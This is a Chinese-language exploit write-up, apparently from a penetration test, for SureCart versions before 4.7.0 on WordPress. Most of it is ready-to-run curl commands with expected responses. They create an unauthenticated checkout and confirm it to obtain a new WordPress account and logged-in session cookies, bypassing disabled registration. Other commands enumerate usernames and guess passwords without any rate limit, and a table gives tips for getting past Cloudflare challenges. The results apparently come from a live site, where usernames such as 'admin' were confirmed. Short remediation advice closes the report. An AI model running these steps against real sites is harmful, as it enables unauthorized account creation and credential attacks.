# SureCart 4.0.1：未认证 checkout → confirm 直接建 WordPress 账号并下发登录会话

## 0. 前置条件
- 目标为 WordPress + SureCart **< 4.7.0**（实测 4.0.1），且 `/wp-json/surecart/v1/` REST 路由可达（无 WAF 拦截/挑战页）。
- 零 Cookie、零 Authorization、零 Nonce；一个自建邮箱（不要求可收信）。
- **必须直连**：`curl -sk --noproxy '*'`（该站走平台代理会在 TLS 层断/被边缘改写，是第一假阴性来源）；UA 用桌面 Chrome 串。
- 站点自身"允许注册"开关可以是关闭状态——本链路不咨询该开关（这正是绕过的关键）。

## 1. 建 checkout（零凭据）
```bash
T=https://<wordpress-host>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C="curl -sk --noproxy '*' -A $UA"

$C -c cj.txt -H 'Content-Type: application/json' \
   -d '{"email":"zz<rand>@example.com"}' \
   "$T/wp-json/surecart/v1/checkouts"
```
命中判据：`HTTP 200` + JSON 里 `object=checkout`、`status=draft`、`live_mode=true`，并给出 `id`（后续用）。响应里还会带 `portal_url`（app.surecart.com 的 portal_redirect 链接），可作旁证但不作为判据。

## 2. confirm → 直接下发 WordPress 登录会话（核心判据）
```bash
$C -b cj.txt -c cj.txt -H 'Content-Type: application/json' -d '{}' \
   -D hdr.txt \
   "$T/wp-json/surecart/v1/checkouts/<checkout_id>/confirm"
```
命中判据（缺一不可）：
- `HTTP 200`，body 形如 `{"customer":{"id":"<uuid>","email":"<自建邮箱>"},"status":"draft"}`
- 响应头出现 `set-cookie: wordpress_logged_in_<hash>=<urlencoded邮箱>|...; path=/; secure; HttpOnly`
- 同时出现 `set-cookie: wordpress_sec_<hash>=...; path=/wp-admin; secure; HttpOnly`（另有 `/wp-content/plugins` 路径的一条）

**只看 200 不算命中，必须看到 `wordpress_logged_in_*` Set-Cookie。**

## 3. 会话有效性自证（防"空壳 Cookie"误报）
```bash
$C -b cj.txt -o /dev/null -w '%{http_code} %{redirect_url}\n' "$T/wp-admin/"
#   期望 302 → https://<host>/dashboard/（不是 wp-login）
$C -b cj.txt "$T/dashboard/"
#   期望 200 + 大页面，标题含 Dashboard，正文含 Orders/Invoices/Plans/Downloads/Account/Log Out 与自建邮箱
NONCE=$($C -b cj.txt "$T/wp-admin/admin-ajax.php?action=sc-rest-nonce")
$C -b cj.txt -H "X-WP-Nonce: $NONCE" "$T/wp-json/wp/v2/users/me?context=edit"
#   期望 200 {"id":<新用户ID>,"username":"<自建邮箱>","name":"<自建邮箱>","email":"<自建邮箱>",...}
```
判据：`wp/v2/users/me` 返回新建用户 id ⇒ WordPress 用户实体已真实落库（不是仅发了一个孤立 Cookie）。

同时做注册开关对照：`POST /wp-login.php?action=register` → 报注册关闭/错误，而上述链路仍成功 ⇒ 明确是绕过站点注册策略。

## 4. 权限边界（必须如实写，别夸大）
用同一会话 + nonce 请求：
- `GET /wp-json/surecart/v1/{settings,integrations,licenses,orders,invoices,coupons}` → 全部 `403 rest_forbidden`
- `POST /wp-json/surecart/v1/customers` → `403`

⇒ 得到的是 **subscriber/客户级** 会话，不是管理员；不能直接读订单/配置/发卡。价值在于"匿名即可控一个真实站点账号 + 可持久复用会话"，而不是后台接管。

## 5. 同插件的附带面：未鉴权登录 / 用户名枚举（可独立利用）
参数名实测是 `login`（传 email/username 会被当成空用户名）：
```bash
$C -H 'Content-Type: application/json' -d '{"login":"<candidate>","password":"x"}' "$T/wp-json/surecart/v1/login"
#   用户存在且口令错 → HTTP 500 {"code":"incorrect_password","message":"The provided password is an invalid application password."}
#   用户不存在       → HTTP 500 {"code":"invalid_username","message":"The username <strong>...</strong> is not registered on this site. ..."}
#   传邮箱形态       → 500 {"code":"invalid_email"}
$C -H 'Content-Type: application/json' -d '{"login":"<candidate>"}' "$T/wp-json/surecart/v1/check_email"
#   存在 → 200 true；不存在 → 500 invalid_username
```
- 方法矩阵：POST / PUT / PATCH 均被路由接受（`methods=["POST","PUT","PATCH"]`）。
- 连续 10+ 次失败无 429 / Retry-After / 验证码 / 账号锁定 ⇒ 无速率限制的在线口令验证面 + 用户名枚举 oracle（实测可确认 `cbshs`、`admin` 存在）。
- 边界：未做字典式爆破、未取得管理员口令；不要把它写成"已接管后台"。

## 6. 常见失败原因
| 现象 | 原因 | 处置 |
|---|---|---|
| 403 / "Just a moment" / 挑战页 | 走了代理或出口被 CF 拦 | `--noproxy '*'` 直连；必要时换干净出口 |
| confirm 返回 200 但无 Set-Cookie | 插件已修复（≥4.7.0）或 checkout 非 draft | 先核对版本；确认第 1 步 id 来自同一次响应 |
| `/wp-json/` 404/被改写 | 固定链接或安全插件禁用 REST | 试 `/?rest_route=/surecart/v1/checkouts` 形态 |
| users/me 401 | 少了 `X-WP-Nonce` 或 Cookie 未带上 | 先取 sc-rest-nonce，Cookie 用 -b/-c 同一 jar |
| 只验证到 200 就收工 | 把业务受理当会话下发 | 必须完成第 3 步三项自证 |

## 7. 修复建议
- 升级 SureCart ≥ 4.7.0；
- confirm 流程前置校验站点注册开关与邮箱验证；
- 给 `/surecart/v1/login`、`/check_email` 加鉴权（至少 nonce + 速率限制 + 统一失败文案）。

## 8. 影响判定
observed：零凭据创建真实 WordPress 用户（实测 id=51）并拿到可用的 `wordpress_logged_in_*` 会话，能登录 `/dashboard/`、能带 nonce 调 `wp/v2/users/me`；站点注册开关为关闭状态仍被绕过。
未自证：未取得管理员权限，未读取任何 surecart 管理级数据（全部 403）。
定级：high（未认证身份创建 + 有效会话下发，可批量造号；但权限止于 subscriber）。